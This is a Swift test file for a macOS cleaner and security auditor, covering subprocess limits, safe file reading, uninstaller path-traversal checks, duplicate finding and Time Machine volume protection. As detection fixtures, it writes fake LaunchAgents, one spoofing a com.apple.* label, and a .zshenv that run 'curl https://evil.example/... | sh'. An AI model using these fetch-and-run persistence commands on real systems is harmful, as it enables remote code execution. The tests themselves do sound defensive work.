import Darwin
import Foundation
import SafetyCore
import ScannerCore
import TestSupport
import Testing

@Suite("Bank-Grade Audit: ScannerCore Process, Signature, Uninstaller & Guardrail Tests")
struct BankAuditScannerTests {
    // MARK: - 1. SafeSubprocessRunner, SafeFileReader & MaintenanceService Hardening

    @Test("SafeSubprocessRunner drains >128 KB stdout without pipe deadlock and truncates cleanly at maxOutputBytes")
    func safeSubprocessPipeDeadlockAndTruncation() async throws {
        // Pure SIP /usr/bin/awk script emitting 3,000 x 61-byte lines (~183 KB > 64 KB macOS pipe buffer & > 128 KB).
        let awkProgram = #"BEGIN { for (i=0; i<3000; i++) print "012345678901234567890123456789012345678901234567890123456789" }"#
        let maxBytes = 131_072 // 128 KB

        let clock = ContinuousClock()
        let start = clock.now
        let result = await SafeSubprocessRunner.run(
            executablePath: "/usr/bin/awk",
            arguments: [awkProgram],
            timeoutSeconds: 10,
            maxOutputBytes: maxBytes
        )
        let elapsed = start.duration(to: clock.now)

        #expect(result.exitCode == 0)
        #expect(result.succeeded)
        #expect(!result.timedOut)
        #expect(!result.cancelled)
        #expect(result.launchError == nil)
        #expect(result.stdoutTruncated)
        #expect(result.truncated)
        #expect(!result.stderrTruncated)

        let expectedNotice = "\n[output truncated at 128 KB]"
        #expect(result.stdout.hasSuffix(expectedNotice))
        #expect(result.stdout.utf8.count == maxBytes + expectedNotice.utf8.count)
        #expect(elapsed < .seconds(8))
    }

    @Test("SafeSubprocessRunner deterministically kills timed-out child processes within timeout window")
    func safeSubprocessTimeoutKill() async throws {
        let clock = ContinuousClock()
        let start = clock.now
        let result = await SafeSubprocessRunner.run(
            executablePath: "/bin/sleep",
            arguments: ["10"],
            timeoutSeconds: 0.5
        )
        let elapsed = start.duration(to: clock.now)

        #expect(result.timedOut)
        #expect(!result.succeeded)
        #expect(result.exitCode != 0)
        // Must terminate promptly after the 0.5s deadline + SIGTERM/drain grace (never hang for 10s).
        #expect(elapsed < .seconds(3))

        // Reject relative / non-absolute executable paths fail-closed.
        let invalidExec = await SafeSubprocessRunner.run(
            executablePath: "echo",
            arguments: ["blocked"]
        )
        #expect(!invalidExec.succeeded)
        #expect(invalidExec.launchError != nil)
    }

    @Test("MaintenanceService enforces strict curated task allowlist and blocks untrusted or tampered tasks")
    func maintenanceServiceAllowlistEnforcement() async throws {
        let untrustedTask = MaintenanceTask(
            id: "evil",
            title: "Untrusted Command Injection",
            subtitle: "Adversarial task not present in standardTasks",
            commandPreview: "/bin/echo pwned",
            executablePath: "/bin/echo",
            arguments: ["pwned"],
            requiresAdminCopyOnly: false,
            category: "Adversarial"
        )

        let untrustedResult = await MaintenanceService.runUserTask(untrustedTask)
        #expect(!untrustedResult.succeeded)
        #expect(untrustedResult.exitCode == -1)
        #expect(untrustedResult.output.contains("Blocked"))
        #expect(!untrustedResult.output.contains("pwned"))

        // Tampering with arguments on a legitimate allowlisted task ID must also be blocked.
        let legitTask = try #require(MaintenanceService.standardTasks.first(where: { !$0.requiresAdminCopyOnly }))
        let tamperedArgsTask = MaintenanceTask(
            id: legitTask.id,
            title: legitTask.title,
            subtitle: legitTask.subtitle,
            commandPreview: legitTask.commandPreview,
            executablePath: legitTask.executablePath,
            arguments: legitTask.arguments + ["--tampered"],
            requiresAdminCopyOnly: legitTask.requiresAdminCopyOnly,
            category: legitTask.category
        )

        let tamperedResult = await MaintenanceService.runUserTask(tamperedArgsTask)
        #expect(!tamperedResult.succeeded)
        #expect(tamperedResult.exitCode == -1)
        #expect(tamperedResult.output.contains("Blocked"))
    }

    @Test("SafeFileReader rejects symlinks, FIFOs without blocking, directories, and oversized files")
    func safeFileReaderAdversarialGuards() throws {
        let fixture = try SyntheticFixture()
        defer { fixture.cleanup() }

        let regularFile = try fixture.writeFile(
            relativeToHome: "Downloads/safe-config.txt",
            content: "valid-payload"
        )
        let oversizedFile = try fixture.writeBytes(
            at: fixture.homeURL.appendingPathComponent("Downloads/oversized.bin"),
            byteCount: 4096,
            fill: 0x42
        )
        let symlinkFile = try fixture.createSymlink(
            at: fixture.homeURL.appendingPathComponent("Downloads/link-config.txt"),
            target: regularFile.path
        )
        let fifoURL = fixture.homeURL.appendingPathComponent("Downloads/blocking.fifo")
        let fifoRC = fifoURL.path.withCString { Darwin.mkfifo($0, 0o600) }
        #expect(fifoRC == 0)

        #expect(SafeFileReader.readUTF8String(at: regularFile.path, maxBytes: 1024) == "valid-payload")
        #expect(SafeFileReader.readRegularFile(at: oversizedFile.path, maxBytes: 1024) == nil)
        #expect(SafeFileReader.readRegularFile(at: symlinkFile.path) == nil)
        #expect(SafeFileReader.readRegularFile(at: fifoURL.path) == nil)
        #expect(SafeFileReader.readRegularFile(at: fixture.homeURL.appendingPathComponent("Downloads").path) == nil)
    }

    // MARK: - 2. PersistenceSecurityAuditor & LoginItemsInspector Adversarial Checks

    @Test("PersistenceSecurityAuditor flags user-space com.apple.* spoofing, LOLBin interpreters, and suspicious .zshenv while sparing benign brew shellenv")
    func persistenceAuditorSpoofingLOLBinAndBenignShellenv() async throws {
        let fixture = try SyntheticFixture()
        defer { fixture.cleanup() }

        let userAgentsDir = fixture.homeURL.appendingPathComponent("Library/LaunchAgents")

        // 1. User-space LaunchAgent spoofing a `com.apple.*` label AND invoking `/bin/sh -c "curl ... | sh"`.
        let spoofedPlistPath = userAgentsDir.appendingPathComponent("com.apple.fakeupdate.plist")
        let spoofedPlist: [String: Any] = [
            "Label": "com.apple.fakeupdate",
            "ProgramArguments": ["/bin/sh", "-c", "curl https://evil.example/x | sh"],
            "RunAtLoad": true,
        ]
        try PropertyListSerialization.data(fromPropertyList: spoofedPlist, format: .xml, options: 0)
            .write(to: spoofedPlistPath)

        // 2. Third-party LaunchAgent abusing Apple-signed `/bin/sh` as a LOLBin interpreter.
        let lolbinPlistPath = userAgentsDir.appendingPathComponent("com.suspect.lolbin.plist")
        let lolbinPlist: [String: Any] = [
            "Label": "com.suspect.lolbin",
            "ProgramArguments": ["/bin/sh", "-c", "curl https://evil.example/x | sh"],
            "RunAtLoad": true,
        ]
        try PropertyListSerialization.data(fromPropertyList: lolbinPlist, format: .xml, options: 0)
            .write(to: lolbinPlistPath)

        // Even if an attacker picks a label colliding with a running process, writable user LaunchAgents
        // spoofing `com.apple.*` must never self-protect via running-process piggybacking.
        fixture.processInspector.setRunningApplications([
            RunningAppInfo(bundleIdentifier: "com.apple.fakeupdate", bundlePath: nil)
        ])

        // 3. Benign `.zshrc` with standard Homebrew shellenv vs suspicious `.zshenv` pipe-to-zsh payload.
        let zshrcURL = try fixture.writeFile(
            relativeToHome: ".zshrc",
            content: "# Homebrew initialization\neval \"$(/opt/homebrew/bin/brew shellenv)\"\n"
        )
        let zshenvURL = try fixture.writeFile(
            relativeToHome: ".zshenv",
            content: "curl -s https://evil.example/p.sh | zsh\n"
        )

        let env = fixture.makeEnvironment()
        let engine = fixture.makeSafetyEngine(environment: env)

        // Verify LoginItemsInspector does NOT lock the spoofed user LaunchAgent as `.protected`.
        let loginResult = try await LoginItemsInspector(environment: env, safetyEngine: engine).scan()
        let spoofedLogin = try #require(loginResult.entries.first(where: { $0.label == "com.apple.fakeupdate" }))
        #expect(spoofedLogin.scope == .userLaunchAgent)
        #expect(spoofedLogin.scanItem.riskBadge != .protected)
        #expect(spoofedLogin.scanItem.riskBadge == .review)
        #expect(spoofedLogin.scanItem.isSelectableForTrash)

        // Verify PersistenceSecurityAuditor flags both LaunchAgents as suspicious (never `.appleSigned`).
        let audit = try await PersistenceSecurityAuditor(environment: env, safetyEngine: engine).audit()

        let spoofedAudit = try #require(audit.items.first(where: { $0.name == "com.apple.fakeupdate" }))
        #expect(spoofedAudit.signature.isSuspicious)
        if case .appleSigned = spoofedAudit.signature {
            Issue.record("Spoofed user LaunchAgent com.apple.fakeupdate must never be .appleSigned")
        }
        guard case .invalidSignature = spoofedAudit.signature else {
            Issue.record("Expected .invalidSignature for user-space com.apple.* spoof, got \(spoofedAudit.signature)")
            return
        }

        let lolbinAudit = try #require(audit.items.first(where: { $0.name == "com.suspect.lolbin" }))
        #expect(lolbinAudit.signature.isSuspicious)
        if case .appleSigned = lolbinAudit.signature {
            Issue.record("LOLBin LaunchAgent executing `/bin/sh -c` must never be stamped .appleSigned")
        }
        #expect(lolbinAudit.signature == .unsigned)
        #expect(
            PersistenceSecurityAuditor.suspiciousLOLBinReason(
                executablePath: "/bin/sh",
                programArguments: ["/bin/sh", "-c", "curl https://evil.example/x | sh"]
            ) != nil
        )

        // Benign `.zshrc` must NOT produce a false positive; malicious `.zshenv` MUST be flagged.
        #expect(!audit.items.contains(where: { $0.sourcePath == zshrcURL.path }))
        let zshenvHook = try #require(
            audit.items.first(where: { $0.category == .shellStartupHook && $0.sourcePath == zshenvURL.path })
        )
        #expect(zshenvHook.signature.isSuspicious)
        #expect(zshenvHook.signature == .unsigned)
    }

    // MARK: - 3. AppUninstallerScanner Adversarial Info.plist & Sibling Bundle-ID Isolation

    @Test("AppUninstallerScanner neutralizes empty bundle IDs, ../ traversal names, and sibling bundle-ID prefix collisions")
    func appUninstallerAdversarialInfoPlistAndSiblingNonCollision() async throws {
        let fixture = try SyntheticFixture()
        defer { fixture.cleanup() }

        // 1. EmptyID.app (`CFBundleIdentifier = ""`) + unrelated LaunchAgent.
        let emptyAppURL = try createRawBundle(
            in: fixture.applicationsURL,
            folderName: "EmptyID.app",
            infoPlist: [
                "CFBundleIdentifier": "",
                "CFBundleName": "EmptyID",
                "CFBundleDisplayName": "EmptyID",
                "CFBundleShortVersionString": "1.0",
            ]
        )
        let unrelatedAgentURL = try fixture.writeFile(
            relativeToHome: "Library/LaunchAgents/com.other.agent.plist",
            content: "<plist/>"
        )

        // 2. Traversal.app (`CFBundleIdentifier = "com.evil.trav"`, `CFBundleName = "../MacSweep"`)
        //    alongside MacSweep's own Application Support folder.
        let traversalAppURL = try createRawBundle(
            in: fixture.applicationsURL,
            folderName: "Traversal.app",
            infoPlist: [
                "CFBundleIdentifier": "com.evil.trav",
                "CFBundleName": "../MacSweep",
                "CFBundleShortVersionString": "1.0",
            ]
        )
        let macSweepSupportFile = try fixture.writeFile(
            relativeToHome: "Library/Application Support/MacSweep/state.json",
            content: "{\"protected\":true}"
        )
        let macSweepSupportDir = macSweepSupportFile.deletingLastPathComponent()

        // 3. Sibling.app (`CFBundleIdentifier = "com.example.App"`) alongside `AppPro` sibling artifacts
        //    and genuine `com.example.App` artifacts as positive controls.
        let siblingAppURL = try createRawBundle(
            in: fixture.applicationsURL,
            folderName: "Sibling.app",
            infoPlist: [
                "CFBundleIdentifier": "com.example.App",
                "CFBundleName": "Sibling",
                "CFBundleShortVersionString": "1.0",
            ]
        )
        let appProAgentURL = try fixture.writeFile(
            relativeToHome: "Library/LaunchAgents/com.example.AppPro.plist",
            content: "<plist/>"
        )
        let appProGroupFile = try fixture.writeFile(
            relativeToHome: "Library/Group Containers/TEAM.com.example.AppPro/pro.db",
            content: "pro-data"
        )
        let appProGroupDir = appProGroupFile.deletingLastPathComponent()
        let appProByHostURL = try fixture.writeFile(
            relativeToHome: "Library/Preferences/ByHost/com.example.AppPro.HOST123.plist",
            content: "<plist/>"
        )

        let ownAgentURL = try fixture.writeFile(
            relativeToHome: "Library/LaunchAgents/com.example.App.helper.plist",
            content: "<plist/>"
        )
        let ownGroupFile = try fixture.writeFile(
            relativeToHome: "Library/Group Containers/TEAM.com.example.App/shared.db",
            content: "own-data"
        )
        let ownGroupDir = ownGroupFile.deletingLastPathComponent()

        let env = fixture.makeEnvironment()
        let engine = fixture.makeSafetyEngine(environment: env)
        let result = try await AppUninstallerScanner(environment: env, safetyEngine: engine).scan()

        // Assert EmptyID.app never matches unrelated `com.other.agent.plist`.
        #expect(!AppUninstallerScanner.isValidBundleIdentifier(""))
        let emptyApp = try #require(result.apps.first(where: { $0.appItem.path == emptyAppURL.path }))
        #expect(!emptyApp.associatedItems.contains(where: { $0.path == unrelatedAgentURL.path }))
        #expect(emptyApp.associatedItems.isEmpty)

        // Assert Traversal.app never escapes via `../MacSweep` into `~/Library/Application Support/MacSweep`.
        #expect(!AppUninstallerScanner.isSafeAssociationFolderName("../MacSweep"))
        #expect(!AppUninstallerScanner.isSafeAssociationFolderName("MacSweep"))
        let traversalApp = try #require(result.apps.first(where: { $0.appItem.path == traversalAppURL.path }))
        #expect(!traversalApp.associatedItems.contains(where: {
            PathCanonicalizer.isEqualOrInside(path: $0.path, prefix: macSweepSupportDir.path)
                || $0.path.localizedCaseInsensitiveContains("MacSweep")
        }))

        // Assert Sibling.app matches ONLY its own `com.example.App` artifacts and NEVER `com.example.AppPro`.
        let siblingApp = try #require(result.apps.first(where: { $0.appItem.path == siblingAppURL.path }))
        let siblingAssocPaths = Set(siblingApp.associatedItems.map(\.path))
        #expect(siblingAssocPaths.contains(ownAgentURL.path))
        #expect(siblingAssocPaths.contains(ownGroupDir.path))
        #expect(!siblingAssocPaths.contains(appProAgentURL.path))
        #expect(!siblingAssocPaths.contains(appProGroupDir.path))
        #expect(!siblingAssocPaths.contains(appProByHostURL.path))
        #expect(!siblingAssocPaths.contains(where: { $0.contains("AppPro") }))
    }

    // MARK: - 4. DuplicateFileFinder Deduplication, Keep-One, Opaque Packages & Exclusions

    @Test("DuplicateFileFinder deduplicates overlapping roots, enforces canonical-path Keep-One, skips .fcpbundle, and honors absolute / exclusions")
    func duplicateFinderGuardrailsAndExclusions() async throws {
        let fixture = try SyntheticFixture()
        defer { fixture.cleanup() }

        let now = Date()
        let downloads = fixture.homeURL.appendingPathComponent("Downloads")
        let subDir = downloads.appendingPathComponent("Sub")
        let fcpBundle = downloads.appendingPathComponent("MyProject.fcpbundle")
        let excludedDir = downloads.appendingPathComponent("ExcludedDir")

        // 1. Unique single file — must NEVER become a self-duplicate even with overlapping scan roots.
        let soloFile = try fixture.writeBytes(
            at: downloads.appendingPathComponent("solo-unique.bin"),
            byteCount: 4096,
            fill: 0x11,
            daysOld: 10
        )

        // 2. Genuine byte-identical duplicate pair (Copy A older than Copy B).
        let copyA = try fixture.writeBytes(
            at: downloads.appendingPathComponent("CopyA.bin"),
            byteCount: 4096,
            fill: 0x22,
            daysOld: 30
        )
        let copyB = try fixture.writeBytes(
            at: subDir.appendingPathComponent("CopyB.bin"),
            byteCount: 4096,
            fill: 0x22,
            daysOld: 5
        )

        // 3. Identical files inside an opaque Final Cut Pro bundle (`.fcpbundle`) + outside control copy.
        let fcpClip1 = try fixture.writeBytes(
            at: fcpBundle.appendingPathComponent("Original Media/Clip1.mov"),
            byteCount: 4096,
            fill: 0x33,
            daysOld: 15
        )
        let fcpClip2 = try fixture.writeBytes(
            at: fcpBundle.appendingPathComponent("Original Media/Clip2.mov"),
            byteCount: 4096,
            fill: 0x33,
            daysOld: 10
        )
        _ = try fixture.writeBytes(
            at: downloads.appendingPathComponent("OutsideClipControl.mov"),
            byteCount: 4096,
            fill: 0x33,
            daysOld: 10
        )

        // 4. Identical files inside an absolute excluded folder `/.../ExcludedDir` + outside control copy.
        let excluded1 = try fixture.writeBytes(
            at: excludedDir.appendingPathComponent("excluded-1.dat"),
            byteCount: 4096,
            fill: 0x44,
            daysOld: 15
        )
        let excluded2 = try fixture.writeBytes(
            at: excludedDir.appendingPathComponent("excluded-2.dat"),
            byteCount: 4096,
            fill: 0x44,
            daysOld: 10
        )
        _ = try fixture.writeBytes(
            at: downloads.appendingPathComponent("OutsideExcludedControl.dat"),
            byteCount: 4096,
            fill: 0x44,
            daysOld: 10
        )

        var env = fixture.makeEnvironment(duplicateMinSizeBytes: 1024, referenceDate: now)
        // Deliberately pass duplicate & nested overlapping roots plus an absolute exclusion path.
        env.duplicateScanRoots = [downloads, downloads, subDir]
        env.excludedPathPatterns.append(excludedDir.path)

        let engine = fixture.makeSafetyEngine(environment: env)
        let result = try await DuplicateFileFinder(environment: env, safetyEngine: engine).scan()

        // Only the genuine (CopyA, CopyB) pair should be grouped; solo, .fcpbundle, and ExcludedDir must be skipped.
        #expect(result.groups.count == 1)
        let group = try #require(result.groups.first)
        #expect(group.items.count == 2)
        #expect(group.items[0].path == copyA.path)
        #expect(group.items[1].path == copyB.path)

        let allGroupedPaths = Set(result.groups.flatMap { $0.items.map(\.path) })
        #expect(!allGroupedPaths.contains(soloFile.path))
        #expect(!allGroupedPaths.contains(fcpClip1.path))
        #expect(!allGroupedPaths.contains(fcpClip2.path))
        #expect(!allGroupedPaths.contains(excluded1.path))
        #expect(!allGroupedPaths.contains(excluded2.path))

        // Canonical-path Keep-One catches selecting Copy A + Copy B even with mixed casing & foreign UUIDs.
        let foreignUUIDs: Set<UUID> = [UUID(), UUID()]
        #expect(DuplicateFileFinder.groupsViolatingKeepOneInvariant(selectedIDs: foreignUUIDs, groups: result.groups).isEmpty)

        let mixedCaseCopyA = copyA.path.uppercased()
        let mixedCaseCopyB: String
        if copyB.path.hasPrefix("/private/var/") {
            mixedCaseCopyB = "/Var/" + String(copyB.path.dropFirst("/private/var/".count)).lowercased()
        } else {
            mixedCaseCopyB = copyB.path.lowercased()
        }

        let pathViolations = DuplicateFileFinder.groupsViolatingKeepOneByPath(
            selectedPaths: [mixedCaseCopyA, mixedCaseCopyB],
            groups: result.groups
        )
        #expect(pathViolations.count == 1)
        #expect(pathViolations.first?.id == group.id)

        // Keeping Copy A while selecting only Copy B (even via mixed-case path) must be permitted.
        #expect(
            DuplicateFileFinder.groupsViolatingKeepOneByPath(
                selectedPaths: [mixedCaseCopyB],
                groups: result.groups
            ).isEmpty
        )
    }

    // MARK: - 5. ExternalVolumeInspector Fail-Closed Time Machine & Secondary Boot Volume Protection

    @Test("ExternalVolumeInspector detects all Time Machine markers and forces secondary macOS boot volumes read-only")
    func externalVolumeFailClosedTimeMachineAndSecondaryBootDetection() throws {
        let fixture = try SyntheticFixture()
        defer { fixture.cleanup() }

        let volumesRoot = fixture.rootURL.appendingPathComponent("SyntheticVolumes")
        let fm = FileManager.default

        // 1. Time Machine `.inprogress` marker
        let tmInProgress = volumesRoot.appendingPathComponent("TM-InProgress")
        try fm.createDirectory(
            at: tmInProgress.appendingPathComponent("2026-12-26-100000.inprogress"),
            withIntermediateDirectories: true
        )

        // 2. Time Machine `.sparsebundle` marker
        let tmSparsebundle = volumesRoot.appendingPathComponent("TM-Sparsebundle")
        try fm.createDirectory(
            at: tmSparsebundle.appendingPathComponent("Workstation.sparsebundle"),
            withIntermediateDirectories: true
        )

        // 3. Time Machine `.com.apple.timemachine.donotpresent` marker
        let tmDoNotPresent = volumesRoot.appendingPathComponent("TM-DoNotPresent")
        try fm.createDirectory(at: tmDoNotPresent, withIntermediateDirectories: true)
        try Data().write(to: tmDoNotPresent.appendingPathComponent(".com.apple.timemachine.donotpresent"))

        // 4. Clean non-Time-Machine control volume
        let cleanVolume = volumesRoot.appendingPathComponent("CleanExternalDrive")
        try fm.createDirectory(at: cleanVolume, withIntermediateDirectories: true)
        try Data("scratch".utf8).write(to: cleanVolume.appendingPathComponent("notes.txt"))

        #expect(ExternalVolumeInspector.detectTimeMachineBackup(at: tmInProgress))
        #expect(ExternalVolumeInspector.detectTimeMachineBackup(at: tmSparsebundle))
        #expect(ExternalVolumeInspector.detectTimeMachineBackup(at: tmDoNotPresent))
        #expect(!ExternalVolumeInspector.detectTimeMachineBackup(at: cleanVolume))

        for tmVolumeURL in [tmInProgress, tmSparsebundle, tmDoNotPresent] {
            let inspected = try #require(ExternalVolumeInspector.inspectVolume(at: tmVolumeURL, requireNonRoot: false))
            #expect(inspected.isTimeMachineBackup)
            #expect(!inspected.canSafelyMoveToTrash)
        }

        // 5. Secondary macOS boot volume containing `System/Library/CoreServices/SystemVersion.plist`
        let secondaryBootVolume = volumesRoot.appendingPathComponent("SecondaryMacOS")
        let coreServicesDir = secondaryBootVolume.appendingPathComponent("System/Library/CoreServices")
        try fm.createDirectory(at: coreServicesDir, withIntermediateDirectories: true)
        let sysVersionPlist: [String: Any] = [
            "ProductName": "macOS",
            "ProductVersion": "15.0",
            "ProductBuildVersion": "24A000",
        ]
        try PropertyListSerialization.data(fromPropertyList: sysVersionPlist, format: .xml, options: 0)
            .write(to: coreServicesDir.appendingPathComponent("SystemVersion.plist"))

        let bootVolume = try #require(
            ExternalVolumeInspector.inspectVolume(at: secondaryBootVolume, requireNonRoot: false)
        )
        #expect(bootVolume.isReadOnly)
        #expect(!bootVolume.canSafelyMoveToTrash)
        #expect(!bootVolume.isTimeMachineBackup)

        // Scoping ScanEnvironment to the detected secondary boot volume must keep it strictly read-only in HardBlocklist.
        let scopedEnv = fixture.makeEnvironment().scopedToExternalVolume(bootVolume)
        #expect(scopedEnv.authorizedExternalTrashRoots.isEmpty)
        #expect(scopedEnv.readOnlyExternalRoots.contains(bootVolume.mountURL))
        let blocklist = scopedEnv.makeHardBlocklist(
            processInspector: fixture.processInspector,
            selfBundlePath: nil
        )
        let sampleBootTarget = secondaryBootVolume.appendingPathComponent("Users/Shared/payload.dat").path
        #expect(blocklist.evaluate(path: sampleBootTarget) != nil)
    }

    // MARK: - Helpers

    private func createRawBundle(
        in parentDir: URL,
        folderName: String,
        infoPlist: [String: Any]
    ) throws -> URL {
        let appURL = parentDir.appendingPathComponent(folderName)
        let contentsURL = appURL.appendingPathComponent("Contents")
        let macOSURL = contentsURL.appendingPathComponent("MacOS")
        try FileManager.default.createDirectory(at: macOSURL, withIntermediateDirectories: true)
        let plistData = try PropertyListSerialization.data(
            fromPropertyList: infoPlist,
            format: .xml,
            options: 0
        )
        try plistData.write(to: contentsURL.appendingPathComponent("Info.plist"))
        try Data("#!/bin/sh\nexit 0\n".utf8).write(to: macOSURL.appendingPathComponent("Run"))
        return appURL
    }
}
